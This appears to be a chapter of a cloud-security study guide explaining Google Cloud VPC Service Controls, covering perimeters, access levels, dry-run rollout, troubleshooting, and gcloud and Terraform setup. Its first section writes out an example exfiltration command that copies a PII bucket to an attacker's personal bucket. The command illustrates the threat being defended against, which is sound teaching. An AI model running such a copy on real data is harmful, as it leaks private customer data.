# VPC Service Controls: Security Perimeters and Access Levels

**VPC Service Controls (VPC-SC)** is Google Cloud's context-aware **data exfiltration prevention** barrier for multi-tenant Google-managed APIs (Cloud Storage, BigQuery, Secret Manager, Cloud KMS, Spanner, Vertex AI, Pub/Sub, etc.). While VPC Firewalls only inspect IP/port traffic inside your private network and Cloud IAM only validates *who* is calling an API, VPC Service Controls establishes an explicit cryptographic and network **Service Perimeter** around your cloud APIs—stopping stolen credentials and malicious insiders from copying sensitive data out to unauthorized external projects or laptops.

---

## 1. Why Cloud IAM Alone Cannot Stop Data Exfiltration

Consider two classic cloud breaches where **Cloud IAM passes every single check**:
1. **Stolen Service Account Key / Token:** An attacker compromises a CI/CD runner or developer workstation and steals valid credentials carrying `roles/bigquery.dataViewer` and `roles/storage.objectViewer`. From their home internet IP, they run `bq extract` or `gcloud storage cp` and steal 10 TB of customer PII.
2. **Compromised Insider ("Bucket-to-Bucket Copy"):** A rogue employee (or compromised GKE pod inside your VPC) legitimately holds read access to `gs://corp-prod-pii-lake`. Using their own external GCP project (`gs://attacker-personal-bucket`), they run:
   ```bash
   gcloud storage cp -r gs://corp-prod-pii-lake/* gs://attacker-personal-bucket/
   ```
   Because the employee has read permission on the corp bucket and write permission on their own personal bucket, **IAM allows the exfiltration completely!**

**How VPC Service Controls Stops Both Attacks:**
- External requests from an attacker's IP (outside the perimeter and failing corporate **Access Levels**) are **immediately denied**—even with valid `roles/owner` credentials!
- Data movement from a protected project inside the perimeter (`corp-prod-pii-lake`) to any project *outside* the perimeter (`attacker-personal-bucket`) is **blocked at Google's API plane**—even when executed from an authorized VM inside your own VPC!

---

## 2. VPC Service Controls Architecture

```text
+-------------------------------------------------------------------------------+
|               ACCESS CONTEXT MANAGER (Organization Access Policy)             |
|                                                                               |
|   [Access Level: corp_trusted_access]                                         |
|    - Corporate NAT CIDR (198.51.100.0/24)                                     |
|    - Endpoint Verification: Encrypted Disk + Corp-Owned OS                    |
|                                                                               |
|  +=========================================================================+  |
|  |  SERVICE PERIMETER: prod_regulated_data_perimeter (ENFORCED)            |  |
|  |                                                                         |  |
|  |  Protected Projects: [prod-datalake-01, prod-kms-01, prod-shared-vpc]   |  |
|  |  Restricted Services: storage.googleapis.com, bigquery.googleapis.com,  |  |
|  |                       cloudkms.googleapis.com, secretmanager.googleapis |  |
|  |                                                                         |  |
|  |   +-------------------------+       +--------------------------------+  |  |
|  |   | Private GKE / GCE VM    |       | BigQuery & GCS (Protected)     |  |  |
|  |   | DNS: *.googleapis.com ──┼──────►│ via restricted.googleapis.com  |  |  |
|  |   |      199.36.153.4/30    | ALLOW | (199.36.153.4/30)              |  |  |
|  |   +-------------------------+       +--------------------------------+  |  |
|  |                                            │                            |  |
|  +============================================┼============================+  |
|                                               │                               |
|   [Attacker IP w/ Stolen SA] ──X BLOCKED      ├──X BLOCKED: Copy to external  |
|   [Corp Laptop + Device Cert] ──► INGRESS OK  └──► EGRESS RULE: Approved SaaS |
+-------------------------------------------------------------------------------+
```

### Core Building Blocks
1. **Access Context Manager (ACM):** Container holding your Access Levels and Service Perimeters. Exists as a single **Organization-level Default Policy** or multiple **Folder/Project Scoped Access Policies** (ideal for large enterprises delegating perimeter autonomy to separate Business Units).
2. **Service Perimeter:** Groups one or more **Protected Projects** (and/or specific VPC Networks) together with a list of **Restricted Services** (e.g., `storage.googleapis.com`, `bigquery.googleapis.com`).
3. **VPC Accessible Services (`vpcAccessibleServices`):** Restricts which Google APIs VMs/GKE pods inside the perimeter are even permitted to invoke (e.g., set to `RESTRICTED-SERVICES` so a compromised VM cannot exfiltrate data through an unrestricted service like Gmail or Google Drive APIs).
4. **Access Levels:** Context-aware conditions evaluated on incoming requests from *outside* the perimeter:
   - **IP Subnetworks:** Corporate egress NAT / VPN CIDR blocks.
   - **Device Policy (Chrome Enterprise / Endpoint Verification):** Require screen lock, disk encryption, OS minimum version, and corp-owned device approval.
   - **Geographic Regions / Custom CEL Conditions** (e.g., require specific identity + corporate IP).
5. **Ingress & Egress Rules (Preferred Exception Model):**
   - **Ingress Rules:** Explicitly permit specific external identities/projects/networks (e.g., CI/CD deployer project or partner SaaS service account) to invoke specific API methods inside the perimeter.
   - **Egress Rules:** Explicitly permit specific internal workloads inside the perimeter to write to a single approved external GCS bucket, Artifact Registry repo, or BigQuery dataset outside the perimeter.
6. **Perimeter Bridges:** Create a **bidirectional** trust link allowing resources in Perimeter A and Perimeter B to communicate across restricted services. *(Best Practice: Prefer directional **Ingress/Egress Rules** over Perimeter Bridges whenever you only need one-way, service-specific sharing.)*

---

## 3. Dry-Run Mode vs Enforced Mode (Golden Rollout Rule)

**NEVER deploy or edit a production VPC Service Controls perimeter directly in Enforced Mode!** Misconfigured perimeters can instantly break Cloud Console UI views, Terraform pipelines, Cloud Build jobs, Dataflow workers, and cross-project Shared VPC pulls.

1. **Create/Update in Dry-Run Mode (`spec`):** Evaluates every real API call against the proposed perimeter rules and logs would-be denials to Cloud Audit Logs with `"dryRun": true`—while **allowing all traffic to pass undisturbed**.
2. **Audit for 1–2 Weeks:** Query Cloud Logging for `protoPayload.metadata.dryRun=true` to uncover hidden dependencies (e.g., GKE pulling container images from a central `shared-artifacts` project, or Cloud Logging sinks writing externally).
3. **Add Minimal Ingress/Egress Rules:** Whitelist only legitimate workflows.
4. **Promote to Enforced Mode (`status`):** Only switch to enforced mode once dry-run violations drop to zero expected traffic.

---

## 4. `restricted.googleapis.com` vs `private.googleapis.com`

When workloads inside private VPC subnets (no external IPs) or on-premises networks (via Cloud Interconnect/VPN) access Google Cloud APIs, DNS and IP routing determine whether VPC Service Controls can fully prevent exfiltration.

| Feature | `restricted.googleapis.com` (VPC-SC Required) | `private.googleapis.com` |
| :--- | :--- | :--- |
| **Virtual IP (VIP) Range** | **`199.36.153.4/30`** (`.4`, `.5`, `.6`, `.7`) | **`199.36.153.8/30`** (`.8`, `.9`, `.10`, `.11`) |
| **Supported APIs** | **ONLY APIs supported by VPC Service Controls** | Almost all Google APIs (including non-VPC-SC APIs) |
| **Exfiltration Defense** | **High** — prevents VMs from reaching unsupported Google APIs to smuggle data out | **Lower** — allows calls to APIs outside VPC-SC protection |
| **DNS Routing Pattern** | Cloud DNS Private Zone `googleapis.com`: wildcard `*.googleapis.com` CNAME -> `restricted.googleapis.com` (A record -> `199.36.153.4–7`) | Cloud DNS Private Zone `googleapis.com`: `*.googleapis.com` CNAME -> `private.googleapis.com` (A record -> `199.36.153.8–11`) |
| **Private Service Connect (PSC) Equivalent** | PSC Endpoint targeting **`vpc-sc`** bundle (internal RFC 1918 IP in your VPC) | PSC Endpoint targeting **`all-apis`** bundle (internal RFC 1918 IP) |

> **Exam & Production Must-Know:** Always pair VPC Service Controls with **`restricted.googleapis.com` (`199.36.153.4/30`)** (or a **Private Service Connect `vpc-sc` endpoint**), enable **Private Google Access** on subnets, and remove default `0.0.0.0/0` internet routes where feasible so workloads cannot bypass `restricted.googleapis.com` via public Google endpoints.

---

## 5. Troubleshooting with `vpcServiceControlsUniqueIdentifier`

Every VPC-SC block (both Enforced and Dry-Run) returns HTTP `403 PERMISSION_DENIED` with message `"Request is prohibited by organization's policy"` and emits a **unique UUID (`vpcServiceControlsUniqueIdentifier`)** into Cloud Audit Logs (`cloudaudit.googleapis.com/policy`).

1. Copy the **`vpcServiceControlsUniqueIdentifier`** from the CLI error output or Cloud Audit Log.
2. Open **Security -> VPC Service Controls -> Troubleshooter** in the Console (or query Cloud Logging) and paste the ID.
3. Inspect `violationReason`:
   - `NO_MATCHING_ACCESS_LEVEL`: Caller IP/device/identity outside the perimeter did not match an Access Level or Ingress Rule.
   - `RESOURCES_NOT_IN_SAME_SERVICE_PERIMETER`: Cross-project API call crossed a perimeter boundary without an Egress/Ingress rule or Bridge.
   - `NETWORK_NOT_IN_SAME_SERVICE_PERIMETER`: Request originated from a VPC outside the perimeter.
   - `SERVICE_NOT_ALLOWED_FROM_VPC`: Blocked by `vpcAccessibleServices`.

---

## 6. Implementation: Console UI, gcloud CLI & Terraform

### Google Cloud Console Path
1. Switch to your **Organization** scope -> navigate to **Security -> Access Context Manager** to create Access Levels (IP ranges, device attributes).
2. Navigate to **Security -> VPC Service Controls** (`console.cloud.google.com/security/service-perimeter`).
3. Click **Manage Policies** (verify Org Policy) -> click **+ New Perimeter**.
4. **Always click the `Dry-run` tab first** (or toggle Dry-run mode) -> add **Projects to Protect**, select **Restricted Services** (`Cloud Storage`, `BigQuery`, `Cloud KMS`, `Secret Manager`), attach **Access Levels**, and define **Ingress/Egress Rules**.
5. Monitor violations in **Logs Explorer** before clicking **Enforce**.

### gcloud CLI Reference
```bash
export POLICY_ID="9876543210" # Get via: gcloud access-context-manager policies list --organization=ORG_ID
export PROJECT_NUM="112233445566"

# 1. Create an Access Level allowing Corporate NAT CIDR
cat <<'EOF' > corp_access_level.yaml
- ipSubnetworks:
    - 198.51.100.0/24
    - 203.0.113.10/32
EOF

gcloud access-context-manager levels create "corp_trusted_ip" \
  --policy="${POLICY_ID}" \
  --title="Corporate Trusted NAT IPs" \
  --basic-level-spec="corp_access_level.yaml"

# 2. Create a DRY-RUN Service Perimeter first (NEVER enforce blindly!)
gcloud access-context-manager perimeters dry-run create "prod_datalake_perimeter" \
  --policy="${POLICY_ID}" \
  --title="Production Data Lake Perimeter" \
  --perimeter-resources="projects/${PROJECT_NUM}" \
  --perimeter-restricted-services="storage.googleapis.com,bigquery.googleapis.com,cloudkms.googleapis.com,secretmanager.googleapis.com" \
  --perimeter-access-levels="corp_trusted_ip" \
  --perimeter-enable-vpc-accessible-services \
  --perimeter-vpc-allowed-services="RESTRICTED-SERVICES"

# 3. Query Dry-Run VPC-SC audit violations in Cloud Logging
gcloud logging read \
  'protoPayload.metadata.@type="type.googleapis.com/google.cloud.audit.VpcServiceControlAuditMetadata" AND protoPayload.metadata.dryRun=true' \
  --organization="123456789012" \
  --limit=20 \
  --format="table(timestamp, protoPayload.authenticationInfo.principalEmail, protoPayload.metadata.violationReason, protoPayload.metadata.vpcServiceControlsUniqueIdentifier)"

# 4. Promote verified Dry-Run config to ENFORCED mode
gcloud access-context-manager perimeters dry-run enforce "prod_datalake_perimeter" \
  --policy="${POLICY_ID}"
```

### Terraform Configuration (`google_access_context_manager_service_perimeter`)
```hcl
resource "google_access_context_manager_access_level" "corp_trusted_ip" {
  parent = "accessPolicies/${var.access_policy_id}"
  name   = "accessPolicies/${var.access_policy_id}/accessLevels/corp_trusted_ip"
  title  = "Corporate Trusted NAT IPs"

  basic {
    conditions {
      ip_subnetworks = ["198.51.100.0/24"]
      device_policy {
        require_screen_lock = true
        allowed_encryption_statuses = [
          "ENCRYPTED"
        ]
      }
    }
  }
}

resource "google_access_context_manager_service_perimeter" "prod_datalake" {
  parent                    = "accessPolicies/${var.access_policy_id}"
  name                      = "accessPolicies/${var.access_policy_id}/servicePerimeters/prod_datalake_perimeter"
  title                     = "Production Data Lake Perimeter"
  use_explicit_dry_run_spec = true

  # Dry-Run Spec (test new changes safely here first)
  spec {
    resources = [
      "projects/${var.datalake_project_number}",
      "projects/${var.kms_project_number}"
    ]

    restricted_services = [
      "storage.googleapis.com",
      "bigquery.googleapis.com",
      "cloudkms.googleapis.com",
      "secretmanager.googleapis.com"
    ]

    access_levels = [
      google_access_context_manager_access_level.corp_trusted_ip.name
    ]

    vpc_accessible_services {
      enable_restriction = true
      allowed_services   = ["RESTRICTED-SERVICES"]
    }

    # Ingress Rule: Allow CI/CD deployer SA from external build project
    ingress_policies {
      ingress_from {
        identities = ["serviceAccount:cicd-deployer@${var.cicd_project_id}.iam.gserviceaccount.com"]
        sources {
          resource = "projects/${var.cicd_project_number}"
        }
      }
      ingress_to {
        resources = ["projects/${var.datalake_project_number}"]
        operations {
          service_name = "bigquery.googleapis.com"
          method_selectors {
            method = "*"
          }
        }
      }
    }

    # Egress Rule: Allow reading container images from central Artifact Registry project
    egress_policies {
      egress_from {
        identity_type = "ANY_IDENTITY"
      }
      egress_to {
        resources = ["projects/${var.artifacts_project_number}"]
        operations {
          service_name = "artifactregistry.googleapis.com"
          method_selectors {
            method = "*"
          }
        }
      }
    }
  }

  # Enforced Status (copy spec here once dry-run logs are clean)
  status {
    resources = [
      "projects/${var.datalake_project_number}",
      "projects/${var.kms_project_number}"
    ]
    restricted_services = [
      "storage.googleapis.com",
      "bigquery.googleapis.com"
    ]
    access_levels = [
      google_access_context_manager_access_level.corp_trusted_ip.name
    ]
  }
}
```

---

| Previous | Index | Next |
| :--- | :---: | ---: |
| [← 04 - Security Command Center SCC Asset Discovery Vulnerability Scanning](./04-Security-Command-Center-SCC-Asset-Discovery-Vulnerability-Scanning.md) | [Index](../../../README.md) | [06 - Secret Manager Centralized Secret Management and Rotation →](./06-Secret-Manager-Centralized-Secret-Management-and-Rotation.md) |
